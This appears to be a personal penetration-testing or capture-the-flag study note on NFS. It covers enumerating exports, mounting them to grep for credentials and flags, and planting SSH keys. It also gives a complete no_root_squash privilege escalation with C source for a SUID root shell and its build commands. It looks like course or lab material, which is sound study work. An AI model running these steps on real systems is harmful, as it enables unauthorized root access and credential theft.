#scanning-enumeration #privesc

NFS (TCP/UDP **2049**, plus **111** rpcbind/portmapper) shares directories over the network. Misconfigured exports leak files and — with `no_root_squash` — give a clean local **root** on the box.

## 1. Find exports
```bash
nmap -p111,2049 -sV -sC <ip>          # rpcinfo + nfs-ls/nfs-showmount scripts
showmount -e <ip>                      # list exported shares + who can mount them
rpcinfo -p <ip>                        # confirm nfs/mountd are registered
```
Look at the export list — a share allowed to `*` (everyone) or your subnet is mountable.

## 2. Mount and read
```bash
sudo mkdir -p /mnt/nfs
sudo mount -t nfs <ip>:/export/path /mnt/nfs -o nolock
ls -la /mnt/nfs
grep -rinE 'pass|key|CYBR401' /mnt/nfs 2>/dev/null     # creds, SSH keys, flags
```
Even read-only, an export of a home dir or `/var/backups` is a credential/flag goldmine → [[Credential Hunting]]. A writable export of someone's `~/.ssh` lets you drop `authorized_keys` → [[SSH Key Theft]].

## 3. Privesc via `no_root_squash` (the big one)
`showmount -e` / `/etc/exports` on the target showing an export with **`no_root_squash`** means: files you create on the share as *root on your attacker box* stay **root-owned on the server**. So plant a root-SUID binary and run it through a shell on the target.

```bash
# On ATTACKER (you are root locally):
sudo mount -t nfs <ip>:/writable/export /mnt/nfs -o nolock
cat > /mnt/nfs/rootsh.c <<'EOF'
#include <unistd.h>
int main(){ setgid(0); setuid(0); execl("/bin/sh","sh",0); return 0; }
EOF
gcc /mnt/nfs/rootsh.c -o /mnt/nfs/rootsh      # compiled as root -> owned by root on the server
sudo chmod +s /mnt/nfs/rootsh                  # set SUID bit (persists on the server)

# On the TARGET (your low-priv shell), in the same directory:
./rootsh          # runs SUID-root -> id shows uid=0 -> root
```
- Needs: a **writable** export **with `no_root_squash`**, and a way to execute the file on the target (any shell there).
- `root_squash` (the default) maps remote root → `nobody`, which **blocks** this — so this only works when the admin explicitly set `no_root_squash`.

## Quick checklist
- [ ] `showmount -e <ip>` — any exports? to whom?
- [ ] mount read-only, grep for creds / keys / flags
- [ ] export writable **and** `no_root_squash`? → SUID-root binary → root
- [ ] writable `~/.ssh` export? → drop `authorized_keys`

---
Related: [[00 Linux Privesc Checklist]] · [[SUID + GTFO Bins]] · [[Credential Hunting]] · [[SSH Key Theft]] · [[Initial Runlist]] · [[Ports]]
